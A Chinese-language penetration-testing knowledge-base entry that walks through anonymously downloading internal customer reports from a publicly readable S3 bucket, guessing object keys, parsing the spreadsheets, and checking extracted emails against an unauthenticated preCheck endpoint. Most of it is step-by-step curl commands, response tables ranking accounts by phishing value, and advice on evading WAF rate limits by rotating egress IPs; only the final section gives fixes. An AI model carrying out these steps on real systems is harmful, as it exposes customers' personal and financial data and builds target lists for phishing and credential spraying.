# 公开读 S3 对象 → 内部运营报表匿名外带 + 未鉴权 preCheck 回验账号

## 一句话

前端静态资源桶开了**对象级公开读**（对象 ACL public-read 或桶策略放行 `s3:GetObject`）。即使匿名 `ListBucket` 返回 403，只要键名能拿到（预签名键注入、前端 JS、分享链接、命名规律），就能**零凭据**直接下载生产运营文档；再用站点登录前的未鉴权账号检查接口（`preCheck` 类）逐条回验，把一份报表变成「真实注册 / 企业账号 / 未设口令」的可用客户清单。

> 与 KB #503（`s3-presigned-url-object-key-to-listbucket-root-listing`）的区别：#503 依赖**任意已登录账号**做键注入换取 ListBucket/GetObject；本条是**完全匿名**的对象读，且增量在内容级影响与账号回验。两者可串联：先用 #503 列键，再用本条匿名取文件。

## 前置条件

- 桶的对象级权限允许匿名读（对象 ACL `public-read`，或 bucket policy 对 `*` 放行 `s3:GetObject`）。**只读对象 ≠ 可列举**，两者权限独立。
- 对象键可获得，任一即可：
  - 预签名 URL 键注入拿到 ListBucket（见 #503）；
  - 前端 JS / HTML / 分享链接 / CDN 目录里出现资源 URL；
  - 键名有规律：`<13 位毫秒时间戳>-<YYYYMMDD> <业务描述>.xlsx`。
- 站点存在登录前账号检查接口，未鉴权即回显账号状态（如 `POST /portal/auth/preCheck`）。

## 复现步骤

### 1) 确认对象可匿名读

```bash
curl -sS -x http://127.0.0.1:17890 \
  'https://<bucket>.s3.<region>.amazonaws.com/<URL-encoded-key>' \
  -o out.bin -D h.txt
# 看状态/长度/类型
head -1 h.txt; grep -i -E 'content-(type|length)' h.txt
file out.bin        # xlsx/zip 应为 PK\x03\x04 开头的 Zip archive
```

判据（同时成立）：

- `HTTP/2 200`
- `Content-Length` 与真实文档量级相符（本例 12,569B，不是几百字节占位）
- `Content-Type: application/vnd.openxmlformats-officedocument.spreadsheetml.sheet`（或 csv/pdf/zip）
- 文件魔数正确：`PK\x03\x04` / `%PDF` / JSON

对照（必做）：

```bash
curl -sS -o /dev/null -w '%{http_code}\n' \
  'https://<bucket>.s3.<region>.amazonaws.com/?list-type=2'
# 403 AccessDenied 是常态，仅说明不可列举，不能据此认为对象不可读
```

### 2) 拿到键名

- 能列桶：筛 `.xlsx/.csv/.zip/.json/.sql/.bak`，优先含 `report/top/deposit/user/export` 等业务词的对象。
- 不能列桶：从目标前端 bundle、HTML 资源引用、客服/分享链接里抓 S3 URL；或按「时间戳-日期 业务名」规律猜。
- 键含空格时 URL 编码为 `%20`，原样放进请求；预签名场景下键要写回业务字段再回读签名 URL（见 #503）。

### 3) 解包确认真实性

```bash
unzip -o out.xlsx -d xlsx_dump
python3 - <<'PY'
import re,html
for f in ['xlsx_dump/xl/sharedStrings.xml','xlsx_dump/xl/worksheets/sheet1.xml']:
    s=open(f,encoding='utf-8').read()
    print(f, len(re.findall(r'<c ', s)), 'cells')
PY
cat xlsx_dump/docProps/core.xml   # lastModifiedBy / created / 作者元数据
```

判据：表头出现 `ACCOUNT_ID / Total_Asset_Amount / EMAIL / 昵称` 等业务字段；行数与"TOP N"命名一致；`docProps` 里的 `lastModifiedBy`、`created` 是内部员工/内部日期 → 属真实业务文档而非占位样例。

### 4) 用未鉴权 preCheck 回验邮箱

```bash
curl -sS 'https://<gateway>/portal/auth/preCheck' \
  -H 'Content-Type: application/json' \
  -H 'Origin: https://<业务前端域>' \
  -d '{"email":"<mail>"}'
```

响应示例：

```json
{"code":0,"data":{"next_step":"password_login","login_preference":"password_email",
 "has_dual_accounts":true,"has_business_account":true,"passkey_available":false}}
```

字段含义 / 判据：

| 回显 | 结论 |
|---|---|
| `code:0` + `next_step:password_login`（或等价下一步） | 该邮箱是**真实注册账号** |
| 明确 `not_found` / 不存在类错误码 | 未注册，清单里可能是历史/外部邮箱 |
| `has_business_account:true` | 企业/机构账号，价值更高 |
| `has_dual_accounts:true` | 个人+企业双账号 |
| `passkey_available:true` | 已启用 Passkey，口令面无效 |
| `force_set_password:true` | 未设口令，只能走邮箱验证码登录 → 钓鱼面最大 |

批量时每条间隔 1–3s，遇 429/WAF 降频并轮换出口；不同出口 IP 结果一致才算稳定。

## 常见失败原因

1. **匿名 GET 403 `AccessDenied`**：对象不公开，只能走预签名键注入（#503）；先确认是对象级还是桶级权限。
2. **200 但只有几百字节 HTML**：SPA 回落或 CDN 兜底页，不是 S3 对象；核对 `Content-Type` 与文件魔数。
3. **本机 S3 域名被中间层劫持**：返回伪造 `NoSuchBucket`/空 XML。必须走真实出口或代理，并核对 `x-amz-request-id`、`Server: AmazonS3`、响应体结构。
4. **键名猜不中**：不要盲扫；回到 #503 的键注入或从前端静态资源里提 URL。
5. **preCheck 全 403/429**：缺 `Origin`/浏览器 UA，或前置 WAF 限流；补齐请求头、降频、换出口。
6. **报表邮箱已脱敏**（`a***@x.com`）：无法回验，价值降为行业/体量情报，不能当账号清单用。

## 影响与延伸

- 匿名拿到「头部客户 + 持仓量级 + 邮箱 + 昵称 + 企业身份」，可直接做定向钓鱼（尤其 `force_set_password=true` 只能邮箱码登录）、凭据喷洒与社工。
- 同一桶常见还存 `.sql/.bak/.env/config.js` 等：公开读一旦确认，应把桶内所有敏感后缀作为独立 finding 逐类取证。
- 与 #503 的 ListBucket 串联可把"猜键"变成"全量清单"；与登录接口无锁定/无验证码结合才有爆破价值（本条只做存在性核对）。

## 修复建议

- 运营/客户文档不要放在前端静态资源桶，单独建私有桶并加审计。
- 桶策略只对明确 prefix 放行 `s3:GetObject`，对象 ACL 默认 `private`；关闭匿名 `ListBucket`。
- 前端资源 URL 使用短时效签名或 CDN 私有回源，不做永久公开对象。
- 登录前接口不回显"账号是否存在 / 是否企业账号 / 是否未设口令"，统一模糊文案并按 IP+账号限速。
